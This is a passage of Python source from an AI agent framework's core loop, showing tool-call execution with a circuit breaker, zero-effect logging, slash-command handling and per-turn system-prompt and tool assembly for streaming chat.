                    _wider = cloud_tools.widen(tool_defs, _full_tool_defs, self._namespace_resolver())
                    if _wider is not None:
                        tool_defs = _wider
                        valid_tools = {t["name"] for t in tool_defs}
                    response = await self._llm.complete_with_tools(
                        messages=messages,
                        tools=tool_defs,
                        system=_effective_system,
                        model=resolved_model,
                        **_max_tokens_kw,
                    )

                    if response.tool_calls:
                        invalid = [tc for tc in response.tool_calls if tc.name not in valid_tools]
                        if invalid:
                            log.warning("process_task: hallucinated tool calls: %s", ", ".join(tc.name for tc in invalid))
                            break

                        messages.append(LLMMessage(role="assistant", content=response.raw_content or response.content))

                        _pt_round_errors = 0
                        _pt_round_total = 0
                        for tc in response.tool_calls:
                            log.info("process_task tool: %s(%s)", tc.name, json.dumps(tc.input)[:100])
                            _pt_tools_attempted.append(tc.name)
                            result = await self._execute_tool(
                                tc.name, tc.input,
                                attribution=getattr(response, "attribution", None),
                            )
                            await self._record_pulse("tool_use", f"{tc.name}")
                            messages.append(LLMMessage(
                                role="tool",
                                content=self._format_tool_result_for_context(
                                    result, tc.name, turn_budget=_pt_turn_tool_budget,
                                ),
                                tool_call_id=tc.id,
                            ))
                            _pt_round_total += 1
                            if tool_call_failed(result):
                                _pt_round_errors += 1

                        _pt_round_error_counts.append(_pt_round_errors)
                        _pt_round_total_counts.append(_pt_round_total)

                        # Fix 5: circuit breaker for process_task. Same
                        # threshold semantics as chat — if the loop is
                        # spinning errors, break and ask the LLM to summarise
                        # honestly. The summary is RETURNED to the caller
                        # (briefing service, reflection, etc.) so the caller
                        # can either accept the honest "X tools failed"
                        # report or escalate to the work queue.
                        _min_rounds = int(_pt_cb.get("min_rounds_before_break", 2))
                        _threshold = float(_pt_cb.get("error_rate_threshold", 0.6))
                        _window = int(_pt_cb.get("window_size_rounds", 2))
                        if len(_pt_round_error_counts) >= _min_rounds and _threshold > 0.0:
                            _win_e = sum(_pt_round_error_counts[-_window:])
                            _win_t = sum(_pt_round_total_counts[-_window:])
                            if _win_t > 0 and (_win_e / _win_t) >= _threshold:
                                log.warning(
                                    "process_task circuit breaker fired: %.2f error rate (%d/%d)",
                                    _win_e / _win_t, _win_e, _win_t,
                                )
                                _pt_success = sum(_pt_round_total_counts) - sum(_pt_round_error_counts)
                                _pt_error = sum(_pt_round_error_counts)
                                _rec_text = ""
                                async for _ch in self._run_chat_recovery(
                                    messages=messages,
                                    system=_effective_system,
                                    trigger="circuit_broken",
                                    tools_attempted=list(_pt_tools_attempted),
                                    success_count=_pt_success,
                                    error_count=_pt_error,
                                    model=resolved_model,
                                ):
                                    _rec_text += _ch.delta
                                return _rec_text or (
                                    f"⚠ process_task aborted: {_pt_error} tool errors "
                                    f"out of {_pt_error + _pt_success}. Original task: {task[:120]}"
                                )

                        continue

                    # No tool calls — final response
                    final_text = response.content
                    if self._is_junk_response(final_text):
                        log.warning("process_task: LLM returned junk JSON instead of content, falling back to basic")
                        # Per-model health evidence (llm/junk, same details
                        # shape as provider.py's llm/error) — this is the
                        # signal the model-health scoreboard counts. The
                        # response echoes the BARE model id; stamp the
                        # resolved routing form cost_log uses so junk and
                        # calls land in one health bucket.
                        _junk_model = self._resolved_model_form(
                            getattr(response, "model", "") or ""
                        )
                        if _junk_model:
                            self._log_activity(
                                "llm", "junk", f"{_junk_model} returned junk output",
                                {"model": _junk_model, "path": "process_task"},
                                importance="medium",
                            )
                        break
                    # RC3 (2026-07-06 audit): do NOT extract triples from the
                    # agent's OWN process_task output. process_task produces
                    # agent-generated prose (briefings, EOD, reflections, career
                    # docs, wiki jobs); extracting it wrote self-narration as
                    # authority=system believed knowledge. User-world facts reach
                    # the graph at their true source (chat/journal/ingest) + the
                    # dream consolidation pipeline, never by re-narrating them.
                    log.info("process_task: %d in, %d out tokens", response.input_tokens, response.output_tokens)
                    await self._record_cost(
                        response.input_tokens, response.output_tokens, action="process_task",
                        cache_read_tokens=response.cache_read_tokens, cache_write_tokens=response.cache_write_tokens,
                        provider_cost=response.provider_cost,
                        model=resolved_model,
                        attribution=getattr(response, "attribution", None),
                    )
                    await self._record_pulse("automation", f"process_task: {task[:80]}")
                    return final_text

                # Fix 1: exhausted tool rounds — use unified recovery handler
                # with FULL accumulated messages context. Previously
                # process_task fell through to a fresh basic completion that
                # had ZERO knowledge of the tools that just ran.
                if _pt_tools_attempted:
                    log.warning(
                        "process_task: tool loop exhausted with %d tools — running recovery",
                        len(_pt_tools_attempted),
                    )
                    _pt_success = sum(_pt_round_total_counts) - sum(_pt_round_error_counts)
                    _pt_error = sum(_pt_round_error_counts)
                    _rec_text = ""
                    async for _ch in self._run_chat_recovery(
                        messages=messages,
                        system=_effective_system,
                        trigger="round_exhausted",
                        tools_attempted=list(_pt_tools_attempted),
                        success_count=_pt_success,
                        error_count=_pt_error,
                        model=resolved_model,
                    ):
                        _rec_text += _ch.delta
                    if _rec_text.strip():
                        return _rec_text

                # Exhausted with no tool work — fall through to basic completion
                log.warning("process_task: tool loop ended without clean response, falling back to basic")

            except LLMError:
                raise
            except Exception:
                log.exception("process_task tool loop failed, falling back to basic")
            finally:
                # Fix 4: zero-effect detection for process_task. High-importance
                # because background callers (daily cycle, reflection, memory)
                # don't see the activity log unless we surface it loudly.
                try:
                    if _pt_tools_attempted and _pt_mutations.is_zero_effect():
                        self._log_activity(
                            "llm", "process_task_zero_effect",
                            (
                                f"process_task called {len(_pt_tools_attempted)} tool(s) "
                                f"but produced no verifiable effect — task: {task[:80]}"
                            ),
                            {
                                "task_preview": task[:200],
                                "tools_attempted": _pt_tools_attempted,
                                "vault_writes": _pt_mutations.vault_writes,
                                "successful_tool_calls": _pt_mutations.tool_calls,
                                "graph_triples": _pt_mutations.graph_triples,
                            },
                            importance="high",
                        )
                        if self._decisions:
                            try:
                                await self._decisions.record(
                                    actor="main",
                                    action_type="process_task",
                                    action_target="zero_effect",
                                    rationale=(
                                        f"process_task attempted {len(_pt_tools_attempted)} tools "
                                        f"but produced no observable effect"
                                    ),
                                    details={
                                        "task_preview": task[:200],
                                        "tools_attempted": _pt_tools_attempted,
                                        "mutations": _pt_mutations.summary(),
                                    },
                                    result_status="zero_effect",
                                    error_type="empty_result",
                                    triggered_by="process_task",
                                )
                            except Exception:
                                log.debug("process_task zero-effect record failed", exc_info=True)
                except Exception:
                    log.debug("process_task zero-effect detection failed", exc_info=True)
                _reset_pt_mutations(_pt_mutations_token)

        # Fallback: basic completion without tools
        try:
            try:
                response = await self._llm.complete(
                    messages=messages,
                    system=_effective_system,
                    model=resolved_model,
                    **_max_tokens_kw,
                    **_schema_kw,
                )
            except TypeError:
                if not _schema_kw:
                    raise
                # Legacy/stub provider without the response_schema kwarg —
                # retry without enforcement (established P2 convention).
                response = await self._llm.complete(
                    messages=messages,
                    system=_effective_system,
                    model=resolved_model,
                    **_max_tokens_kw,
                )
        except LLMError:
            raise
        # RC3 (2026-07-06 audit): process_task output is agent-generated prose,
        # not a knowledge source — see the tool-loop path above for the rationale.
        await self._record_cost(
            response.input_tokens, response.output_tokens, action="process_task",
            cache_read_tokens=response.cache_read_tokens, cache_write_tokens=response.cache_write_tokens,
            provider_cost=response.provider_cost,
            model=resolved_model,
            attribution=getattr(response, "attribution", None),
        )
        await self._record_pulse("automation", f"process_task: {task[:80]}")
        return response.content

    @skill_cost_turn
    async def chat_stream(
        self, conversation_id: str, user_message: str, skip_tools: bool = False,
        system_suffix: str = "", provenance: dict | None = None,
        store_message: str | None = None,
        skip_user_add: bool = False,
        model_override: str | None = None,
        branch_group_id: str | None = None,
        agent_key: str | None = None,
        quick_reply: bool = False,
    ) -> AsyncIterator[StreamChunk]:
        """Streaming chat with tool use support.

        Tool calls are executed non-streaming in a loop. Once the LLM
        produces a final text response (no more tool calls), that
        response is streamed to the client.

        skip_tools: if True, don't provide tools to the LLM (used in
        answering mode where the agent should respond conversationally).

        system_suffix: optional text appended to the system prompt for
        this call only (e.g. channel answering-mode instructions). Not
        persisted — keeps conversation history clean.

        provenance: stamped on the user message at the channel boundary.

        store_message: if provided, this is what gets saved to conversation
        history instead of user_message. Use this when user_message contains
        ephemeral wrapping (e.g. prompt injection defense envelopes) that
        should reach the LLM but not pollute the stored conversation.

        skip_user_add: when True, do NOT insert a new user-role row, do
        NOT fire correction detection, do NOT re-extract entities. Used
        by the regenerate path: the user message already exists (it was
        just edited or kept after truncation), the agent only needs to
        produce a fresh assistant reply against the existing history.

        branch_group_id: message-branching (2026-07-07). When set, the new
        assistant reply is stamped into this sibling group so the UI can
        navigate between alternative replies with ``< n/m >``. Threaded from
        the WebSocket regenerate frame (the REST route stamped the superseded
        reply with the same id). Only affects the INSERT of the draft row —
        mid-stream upserts never touch it. ``None`` on normal turns.
        """
        import json

        # P4.7 (2026-05-19) — open a correlation scope for this chat turn
        # if the caller didn't already establish one (channel adapters
        # like Telegram/WhatsApp open their own ``channel-<name>-*`` scopes
        # upstream; the WebSocket chat path does NOT, so we open ``chat-*``
        # here so activity events fired by tools called inside the turn
        # carry a non-empty correlation_id the UI can match against this
        # message bubble's progress indicator.  Mirrors the pattern in
        # ``chat()`` at line ~767 — set once per task, no explicit reset
        # because contextvars don't leak across asyncio tasks.
        from agntspace.activity.decisions import (
            current_correlation_id,
            new_correlation_id,
            set_correlation_id,
        )
        from agntspace.llm.base import LLMError
        from agntspace.llm.base import Message as LLMMessage
        if not current_correlation_id():
            set_correlation_id(new_correlation_id("chat"))
        _turn_correlation_id = current_correlation_id()
        from agntspace.infra.module_context import normalize_module_context
        from agntspace.llm.budget_ownership import BudgetOwnership, set_budget_ownership

        budget_module = normalize_module_context((provenance or {}).get("module_context"))
        budget_project_id = ""
        if budget_module is not None:
            budget_project_id = str(budget_module.get("selection", {}).get("project") or "")

        # Every provider call causally owned by this turn (primary plus tool
        # loop and other auxiliary calls) inherits the same foreground task.
        # The async task boundary prevents this context from leaking to an
        # unrelated scheduler/background job.
        set_budget_ownership(BudgetOwnership(
            account_id="owner",
            task_id=_turn_correlation_id,
            project_id=budget_project_id,
            relationship="foreground",
        ))
        from agntspace.agent.group_thread import reset_turn_budget

        reset_turn_budget()  # B5: the per-turn dispatch budget starts here

        await self._ensure_fresh_prompt()

        # P4.7 — emit the correlation_id as the FIRST chunk of the turn
        # so the UI can stamp it on this assistant message and filter
        # activity events accordingly. Empty delta + done=False — pure
        # signal chunk; the WS handler forwards it as a dedicated
        # ``correlation_id`` event type without touching the visible
        # delta buffer.  Backward-compat: clients that don't read the
        # field see byte-identical pre-P4.7 behavior (empty-delta
        # chunks are no-ops in the delta-append path).
        if _turn_correlation_id:
            yield StreamChunk(delta="", correlation_id=_turn_correlation_id)

        # P3.1 — `/goal` Ralph-loop slash-command intercept. Runs BEFORE
        # the budget check + LLM call so the primitive works even when
        # the LLM is offline or budget is exhausted. The handler
        # persists the slash command as the user message + persists
        # the response as the assistant message + yields the response
        # as a streaming chunk, then short-circuits with done=True.
        # No LLM call, no tool round-trip.
        try:
            tracker_for_intercept = self._active_goal_tracker
            if (
                tracker_for_intercept is not None
                and not skip_user_add
                and tracker_for_intercept.is_enabled()  # type: ignore[attr-defined]
            ):
                from agntspace.agent.active_goal import (
                    format_command_response,
                    parse_goal_command,
                    split_contract,
                )
                _goal_cmd = parse_goal_command(user_message)
                if _goal_cmd is not None:
                    _stored_in = store_message or user_message
                    await self._memory.add_message(
                        conversation_id, "user", _stored_in, provenance=provenance,
                    )
                    _action, _body = _goal_cmd
                    if _action == "set":
                        # Completion contract (Hermes v0.18 borrow):
                        # "/goal <text> :: <done-when>" splits on the
                        # YAML-configured separator.
                        _comp_cfg = tracker_for_intercept.config().get("completion", {})  # type: ignore[attr-defined]
                        _goal_text, _done_when = split_contract(
                            _body, str(_comp_cfg.get("contract_separator", "::")),
                        )
                        _new_goal = tracker_for_intercept.set_goal(  # type: ignore[attr-defined]
                            conversation_id, _goal_text, done_when=_done_when,
                        )
                        _response = format_command_response("set", new_goal=_new_goal)
                    elif _action == "done_when":
                        _updated = tracker_for_intercept.set_done_when(  # type: ignore[attr-defined]
                            conversation_id, _body,
                        )
                        if _updated is None:
                            _response = format_command_response("done_when_no_goal")
                        else:
                            _response = format_command_response(
                                "done_when", current_goal=_updated,
                            )
                    elif _action == "clear":
                        _prior = tracker_for_intercept.clear_goal(conversation_id)  # type: ignore[attr-defined]
                        if _prior is None:
                            _response = format_command_response("clear_nothing")
                        else:
                            _response = format_command_response("clear", prior_goal=_prior)
                    else:  # status
                        _current = tracker_for_intercept.get_state(conversation_id)  # type: ignore[attr-defined]
                        if _current is None:
                            _response = format_command_response("status_empty")
                        else:
                            _response = format_command_response(
                                "status", current_goal=_current,
                            )
                    await self._memory.add_message(
                        conversation_id, "assistant", _response,
                    )
                    yield StreamChunk(delta=_response, done=False)
                    yield StreamChunk(delta="", done=True)
                    return
        except Exception:
            # Goal-command path is UX polish — broken parser / tracker
            # MUST NOT block the normal chat flow. Fall through to
            # the regular LLM path with the original user_message.
            log.debug("active_goal: slash-command intercept failed", exc_info=True)

        # ARMS Phase 5 — `/compact [keep: …]`: summarise the older part of
        # this conversation now. Like /goal it answers without a chat LLM
        # round; the summarising call is the only model call, and the reply
        # says what happened, including when nothing could be done.
        if not skip_user_add:
            from agntspace.memory import compaction as _compaction

            _cmp_cfg = _compaction.load_config(self._skill_loader)
            _cmp_cmd = _compaction.parse_compact_command(user_message, _cmp_cfg) if _cmp_cfg else None
            if _cmp_cmd is not None:
                await self._memory.add_message(
                    conversation_id, "user", store_message or user_message, provenance=provenance,
                )
                _response = await self._compact_command_reply(conversation_id, _cmp_cmd.keep, _cmp_cfg)
                await self._memory.add_message(conversation_id, "assistant", _response)
                yield StreamChunk(delta=_response, done=False)
                yield StreamChunk(delta="", done=True)
                return

            # `/calibrate [skill:] <wrong> => <true>`: correction + linked
            # memories + a fix noted on the skill (memory/calibrate.py).
            _cal_reply = await self._calibrate_command_reply(conversation_id, user_message)
            if _cal_reply is not None:
                await self._memory.add_message(
                    conversation_id, "user", store_message or user_message, provenance=provenance,
                )
                await self._memory.add_message(conversation_id, "assistant", _cal_reply)
                yield StreamChunk(delta=_cal_reply, done=False)
                yield StreamChunk(delta="", done=True)
                return

            # `/note <skill> <fix>`: park a fix on that skill's backlog
            # (skills/notes.py). No model call; the reply says where it went.
            _note_reply = await self._note_command_reply(conversation_id, user_message)
            if _note_reply is not None:
                await self._memory.add_message(
                    conversation_id, "user", store_message or user_message, provenance=provenance,
                )
                await self._memory.add_message(conversation_id, "assistant", _note_reply)
                yield StreamChunk(delta=_note_reply, done=False)
                yield StreamChunk(delta="", done=True)
                return

        await self._check_budget()

        # Bind the active conversation id for the duration of this chat
        # turn. Tools (especially fire-and-forget plugins that need to
        # post a follow-up message when a background job completes) read
        # ``current_conversation_id()`` to find their way back to this
        # thread. contextvars are task-local; each WS message / HTTP
        # request runs in a fresh task so leakage isn't a real concern.
        _active_conversation_var.set(conversation_id)
        # Same-turn attachment recovery: route_attachment reads this before
        # the DB so a paste in THIS frame cannot miss the bytes.
        _active_user_provenance_var.set(
            provenance if isinstance(provenance, dict) else {},
        )

        # Per-turn taint reset + pending-confirmation classification
        # (2026-08-04). MUST run before the history fetch below — replayed
        # untrusted rows re-mark the fresh scope via sanitize_for_llm, so
        # the taint reflects THIS turn's actual content instead of a
        # process-lifetime latch. The note (approval granted/declined) is
        # folded into the system prompt for this call only.
        # A2: pull this conversation's durable confirmations (a phone approval
        # from another process, an ask that survived a restart) into the gate
        # BEFORE the turn-start classifier looks at them.
        try:
            await self._confirm_gate.hydrate(conversation_id)
        except Exception:
            log.debug("confirmation hydrate failed", exc_info=True)
        _confirm_note = self._confirmation_turn_start(
            conversation_id, user_message, skip_user_add,
        )

        # free-model (H1): resolve the chat model (None when no override + flag
        # off / chat unassigned → byte-identical) + its prompt profile, BEFORE
        # the compose task is created so the prompt can be force-condensed for
        # a weak model. model_override (the inline chat picker / per-conversation
        # pick, slice 6a) wins over the chat slot.
        chat_model, _chat_profile, _paid_notice = await self._prepare_chat_model(
            model_override,
            agent_key=agent_key,
            task_state={"task": user_message, "scope": "conversation"},
        )
        if _paid_notice:
            await self._emit_paid_block(
                conversation_id, store_message or user_message, _paid_notice,
                provenance=provenance, skip_user_add=skip_user_add,
            )
            yield StreamChunk(delta=_paid_notice, done=False)
            yield StreamChunk(delta="", done=True)
            return
        # Pass model= ONLY when a chat model is actually assigned, so the call
        # shape is byte-identical (no model kwarg at all) when unassigned —
        # robust against any LLM stub/provider that predates the model= param.
        _mkw: dict[str, Any] = {"model": chat_model} if chat_model else {}
        # free-model fallback chain — stream() ignores it, but the non-stream
        # tool-call fallbacks in this method honor it. Attached only when set.
        _fbm = self._chat_fallback_models(chat_model)
        if _fbm:
            _mkw["fallback_models"] = _fbm

        # Sprint β (2026-05-11): compose stable prefix + fresh volatile
        # suffix per turn (was: read frozen self._system_prompt set at
        # initialize() time). Volatile data refreshes on every chat turn
        # so the agent always sees current active tasks / today's journal /
        # today's activity instead of a snapshot from boot or the last
        # identity-file mtime change.
        #
        # P4.7 Fix #2 (2026-05-17) — compose runs in PARALLEL with the
        # user-message persist + history fetch below instead of blocking
        # them sequentially. Net: 20-50ms shaved off TTFT per turn (the
        # union of compose + add_message + get_context_messages instead
        # of the sum).
        _compose_task = asyncio.create_task(self._compose_system_prompt(
            store_message or user_message,
            force_condensed=bool(_chat_profile["condensed"]) and not self._local_mode,
            quick_reply=quick_reply,
        ))
        # Store the clean version in conversation history (without prompt
        # guard envelopes), but send the full version to the LLM.
        _stored = store_message or user_message
        if not skip_user_add:
            self._check_journal_candidate(_stored)
            await self._memory.add_message(
                conversation_id, "user", _stored, provenance=provenance,
            )
            # Fire-and-forget: correction detection for trust + entity extraction
            asyncio.create_task(self._check_correction_signal(_stored, conversation_id))
            asyncio.create_task(self._extract_entities(_stored))
            # E — cue-capture "need to buy X" style intents stated in chat, so
            # the open-loops store isn't journal-only (2026-07-15).
            asyncio.create_task(self._capture_open_loops_from_chat(_stored))
            # Phase 2 second-brain — index entity references so the wiki
            # MentionsPanel can surface this conversation on entity pages.
            self._index_chat_mention(_stored, conversation_id)
            # P3.1 — `/goal` Ralph-loop turn bump. Only on REAL chat
            # turns (slash-command intercepts above already returned;
            # regenerate paths skip via the ``skip_user_add`` guard).
            # When this bump exhausts the goal's budget, the goal
            # auto-clears AND the NEXT turn's render_system_block
            # surfaces the one-shot expiration notice. Note: the
            # banner rendered BELOW for THIS turn is correct because
            # bump runs AFTER render — the current turn shows "turn N
            # of M" and the EXHAUSTING turn lifts cleanly.
            try:
                if self._active_goal_tracker is not None:
                    self._active_goal_tracker.bump_turn(conversation_id)  # type: ignore[attr-defined]
            except Exception:
                log.debug("active_goal: bump_turn failed", exc_info=True)
        # Compose await — by now it's typically done (typical compose is
        # ~20-30ms while add_message is ~5-15ms). Fail-soft on
        # CancelledError per legacy behavior.
        _composed_system = await _compose_task
        # Bot thread (A1, 2026-09-02): a conversation bound to a bot runs on that
        # bot's persona prompt (direct-to-human variant of the subagent prompt) —
        # the SAME loop, confirmation gate, prompt guard, memory hooks and
        # correlation prefix; only the identity and the tool surface change.
        # Unknown or inactive bot → the main agent answers and NOTHING is stamped
        # as if a bot had (Rule 16).
        _bot_prompt: str | None = None
        if agent_key and self._orchestrator is not None:
            try:
                _bot_prompt = self._orchestrator.build_bot_thread_prompt(
                    agent_key, context=self._bot_thread_context(),
                )
            except Exception:
                log.warning("bot thread: persona prompt failed for %s — main agent answers",
                            agent_key, exc_info=True)
        if _bot_prompt:
            _composed_system = _bot_prompt
        else:
            agent_key = None
        # Move 3 follow-up (2026-05-11): when catalog/hybrid mode is on,
        # semantic-match the user message against active skills and inject
        # matched skill bodies as a per-turn suffix. No-op when mode=full
        # (bodies already in prompt). The suffix is NOT persisted —
        # bodies disappear from the LLM call after this turn finishes;
        # if the agent needs them on a follow-up turn the match runs
        # again on the new user message.
        #
        # P4.7 Fix #3 (2026-05-17) — async wrapper with 200ms deadline so
        # a slow embedder (Ollama queued behind heavy work) can't stall
        # TTFT. Sync helper unchanged for the 30+ unit tests that exercise
        # it directly.
        _activated_skills = (
            [] if quick_reply else await self._resolve_skill_activation_with_deadline(user_message)
        )
        _activation_suffix = self._render_skill_activation_suffix(_activated_skills)
        # Build the effective system prompt for this call.  The suffix
        # is NOT persisted — it only exists in the LLM call so that
        # channel instructions (answering mode) appear once in the system
        # prompt rather than repeated on every stored user message.
        _effective_system = _composed_system
        if _activation_suffix:
            _effective_system = _effective_system + "\n\n" + _activation_suffix
        if system_suffix:
            _effective_system = _effective_system + "\n\n" + system_suffix
        if _confirm_note:
            _effective_system = _effective_system + "\n\n" + _confirm_note
        # B5 (2026-09-06): a group thread's participants — routing is a lookup.
        try:
            from agntspace.agent.group_thread import participants_note, thread_participants

            _parts = await thread_participants(self._memory, conversation_id)
            if _parts:
                _names = {k: a.name for k, a in getattr(self._orchestrator, "agents", {}).items()} if self._orchestrator else {}
                _bound = (await self._memory.get_conversation_agent(conversation_id) or "").strip()
                _effective_system = _effective_system + "\n\n" + participants_note(_parts, _names, _bound)
        except Exception:
            log.debug("participants note failed", exc_info=True)
        # P3.1 — `/goal` Ralph-loop system-prompt injection. When a goal
        # is active for this conversation, append the rendered banner
        # (turn N of M + the goal text) so the LLM keeps the target in
        # mind. When a previous turn just exhausted the budget, the
        # rendered block carries a one-shot expiration notice so the
        # LLM tells the user "the goal we were working on ran out of
        # turns" instead of silently dropping focus. Fail-soft —
        # broken tracker yields empty string.
        try:
            _goal_tracker = self._active_goal_tracker
            if _goal_tracker is not None:
                _goal_block = _goal_tracker.render_system_block(conversation_id)  # type: ignore[attr-defined]
                if _goal_block:
                    _effective_system = _effective_system + "\n\n" + _goal_block
        except Exception:
            log.debug("active_goal: render_system_block failed", exc_info=True)
        # P4.4 — try cache first for context messages. The cache is
        # invalidated by add_message at the START of this turn, so it
        # will only hit when the WS prefetch (fired at connect) populated
        # it BEFORE the first user message arrived. After turn 1, the
        # add_message invalidator dropped the slot — subsequent reads go
        # live. Honest scope: this saves ~5-15ms on the FIRST turn after
        # tab activation, nothing on subsequent turns.
        cache = self._prefetch_cache
        if isinstance(floor := getattr(self._memory, "replay_after", lambda: None)(), str) and floor:
            cache = None
        history: Any = PREFETCH_MISS
        if cache is not None:
            try:
                history = cache.get_messages(conversation_id)
            except Exception:
                log.debug("prefetch cache get_messages failed", exc_info=True)
                history = PREFETCH_MISS
        if history is PREFETCH_MISS:
            history = await self._memory.get_context_messages(conversation_id)
        from agntspace.security.prompt_guard import mark_prompt_scope_untrusted

        mark_prompt_scope_untrusted([_effective_system, *(m.content for m in history)])
        self._spawn_compaction(conversation_id)

        # free-model H7 (cross-model continuity): NO sanitize is needed here.
        # Conversation history stores the FINAL assistant TEXT only — never
        # provider-specific tool_use / thinking blocks (the tool loop runs
        # in-memory per turn; only text is persisted). So switching the chat
        # model mid-conversation cannot replay model A's structured blocks to
        # model B — the risk H7 guards is structurally absent. The invariant
        # (history content is plain text) is locked by
        # tests/unit/memory/test_history_plain_text_invariant.py; if a future
        # change persists structured blocks into messages.content, that guard
        # fails and a real per-message normalize must be added here.

        # Inject artifact context so the LLM knows what's "in focus"
        # P4.4 — same pattern. Artifact cache stays warm across turns
        # because invalidation only fires on set_artifact / clear_artifact
        # (rare user-driven events). Cached-None IS a valid hit (means
        # "no artifact"); MUST check sentinel, not None.
        _artifact: Any = PREFETCH_MISS
        if cache is not None:
            try:
                _artifact = cache.get_artifact(conversation_id)
            except Exception:
                log.debug("prefetch cache get_artifact failed", exc_info=True)
                _artifact = PREFETCH_MISS
        if _artifact is PREFETCH_MISS:
            _artifact = await self._memory.get_artifact(conversation_id)
        if _artifact:
            _art_ctx = (
                f"[Artifact in focus: {_artifact['type']} at {_artifact['path']}. "
                f"If the user asks to refine, update, or change something, "
                f"it refers to this artifact. Metadata: {_artifact.get('metadata', {})}]"
            )
            history = [LLMMessage(role="system", content=_art_ctx)] + list(history)

        # Phase 3 of main-agent-orchestrator rule (2026-04-28):
        # PRE-FLIGHT structural-gap detection. When the user's input
        # matches an active skill that lacks triggers / tools_granted /
        # registered tool, inject a system-message hint telling the
        # agent to surface the gap explicitly instead of silent
        # fallback. Hints are scoped to this turn (not persisted to
        # conversation history, no base-prompt mutation → cache safe).
        #
        # P4.7 Fix #4 (2026-05-17) — keep the history prepend synchronous
        # (load-bearing: the LLM must see the hint THIS turn) but
        # fire-and-forget the decision-log write so the SQL INSERT
        # doesn't block TTFT by 1-5ms per hint. The decision row is
        # observability only — losing it on cancellation doesn't break
        # the agent loop.
        try:
            from agntspace.agent.preflight import build_preflight_hints
            preflight_hints = build_preflight_hints(
                user_message,
                self._skill_loader,
                self._registry,
            )
            for hint in preflight_hints:
                history = [LLMMessage(role="system", content=hint)] + list(history)
                # Record a decision row so the gap is queryable in
                # /decisions and surfaces in the SkillSchool / capability
                # detector loops. Fail-open per Rule 14 — observability
                # never breaks chat.
                if self._decisions is not None:
                    asyncio.create_task(self._decisions.record(
                        actor="main",
                        action_type="preflight_skill_match",
                        action_target=hint[:120],
                        contract_action="",
                        contract_result="warned",
                        rationale=(
                            "Pre-flight detected a structural-gap "
                            "skill match for the user's input. Hint "
                            "injected into the per-turn message list."
                        ),
                        details={"hint": hint},
                        error_type="structural_gap",
                    ))
        except Exception:
            log.debug("preflight structural-gap detection failed", exc_info=True)

        # A4 (2026-07-21): the last-user-row swap that used to live here
        # (re-inserting the enveloped user_message over the stored clean
        # text for the CURRENT turn only) is gone — get_context_messages
        # now re-envelopes EVERY untrusted channel user row at assembly
        # time (ConversationMemory._replay_envelope), current turn
        # included. The swap was the reason only the live turn was
        # protected while earlier channel messages replayed raw; it also
        # never covered Agent.chat, which has no store_message at all.

        # Get tool definitions — same path for cloud and local (cached).
        # Use contract-filtered list so the LLM never sees tools the
        # contract blocks outright (avoids wasting rounds on blocked calls).
        # free-model (H1): a weak chat-slot model that can't reliably tool-call
        # gets NO tool defs. Local mode ALWAYS keeps tools (its intent fast-path
        # + tool loop need them) — the gate only lets a weak CLOUD model drop
        # them. Default → `not local_mode or local_mode` == True → unchanged.
        from agntspace.infra.module_context import normalize_module_context

        _module_context = normalize_module_context((provenance or {}).get("module_context"))
        _protocol_repair = ToolProtocolRepair(self._skill_loader)
        _include_tools = bool(_chat_profile["include_tools"]) or self._local_mode
        tool_defs = None
        if self._registry and self._tool_executor and not (skip_tools or quick_reply) and _include_tools:
            tool_defs = self._registry.get_contract_filtered_definitions()
        # Bot thread (A1): the bot sees ONLY its own effective tools — access
        # tier + skill grants under the contract ceiling — exactly what a
        # dispatch of that bot would see. No tools → no tool loop.
        if tool_defs and agent_key and self._orchestrator is not None:
            try:
                _bot_allowed = self._orchestrator.get_allowed_tools(agent_key)
                tool_defs = [t for t in tool_defs if t["name"] in _bot_allowed] or None
            except Exception:
                log.warning("bot thread: tool filter failed for %s", agent_key, exc_info=True)

        # Gap-5 (2026-05-27): narrow the ~85-tool surface to the
        # matched skill's tools_granted + minimal base when one
        # executable skill matches the user's input. Closes the
        # "Who is X?" failure mode where the local LLM picked
        # list_merge_proposals instead of query_memory_graph from
        # the wide tool set. Fail-open: returns input unchanged when
        # narrowing didn't fire OR when any boundary check rejects.
        # What this message is about (local turns only; [] for a cloud model).
        _preflight_narrowed = False
        _relevant_names: list[str] = []
        if tool_defs:
            _before_preflight = len(tool_defs)
            if not _module_context:
                tool_defs = self._narrow_tools_for_preflight_match(
                    user_message, tool_defs,
                )
            _preflight_narrowed = len(tool_defs or []) < _before_preflight
            _relevant_names = await self._relevant_tools_for_turn(
                chat_model, user_message, tool_defs,
            )
            # ...and a local model gets only what fits its context. The
            # schema, not the prompt, is what overflows a small GPU.
            tool_defs = self._budget_tools_for_local(
                chat_model, tool_defs,
                module=_module_context["module"] if _module_context else "",
                relevant=_relevant_names,
            )

        # Cloud turns: only the namespaces this turn is about, plus
        # request_tools for the rest ([agent] narrow_cloud_tools).
        _full_tool_defs = tool_defs
        tool_defs = await self._narrow_tools_for_cloud(
            chat_model, user_message, tool_defs,
            history=list(history) if isinstance(history, list) else None,
            module=_module_context["module"] if _module_context else "",
            skip=bool(agent_key) or _preflight_narrowed,
        )

        # Build set of valid tool names for hallucination detection
        valid_tools = {t["name"] for t in tool_defs} if tool_defs else set()

        # Fix 7: guarantee exactly one persisted assistant message per chat
        # turn. Every assistant save goes through ``_save_assistant_msg``,
        # which flips the tracker flag. A ``finally`` clause at the end
        # writes a sentinel if the flag is still False — covers stream
        # generators that exit without a ``done=True`` chunk, Uvicorn
        # request timeouts, and network drops mid-fallback. The invariant
        # is enforced at the function boundary, not inside every path.
        _assistant_save_tracker = [False]
        # Incremental-persist state. The same draft row is updated every
        # time _save_assistant_msg is called within this turn (2026-04-19):
        #   first call → INSERT a new row, remember its id
        #   subsequent calls → UPDATE the same row's content
        #   final call (finalize=True) → clear the streaming flag
        # On WebSocket disconnect, whatever was last persisted survives,
        # so the user sees the partial reply on reconnect.
        _draft_message_id: list[str | None] = [None]
        # 2026-05-23 — per-turn model name closure. Updated whenever the
        # LLM stream emits a done chunk carrying ``response.model``;
        # _save_assistant_msg passes it to upsert_assistant_message on
        # finalize so the row records which model actually fired. List-
        # wrapped for closure mutability. Empty string when no model
        # info surfaced (e.g. error paths) — column accepts that
        # cleanly and the UI just skips the chip.
        _model_name_seen: list[str] = [""]
        # P4.7 Fix #1 (2026-05-17) — fire-and-forget draft seed. The seed
        # insert (4 SQL statements + commit) used to be awaited BEFORE the
        # LLM call, blocking TTFT by 50-200ms on a contended vault. Now it
        # runs as a background task spawned BEFORE the LLM call. The first
        # _save_assistant_msg awaits this task if its id hasn't surfaced
        # yet — guarantees no duplicate rows. Race-free: seed always
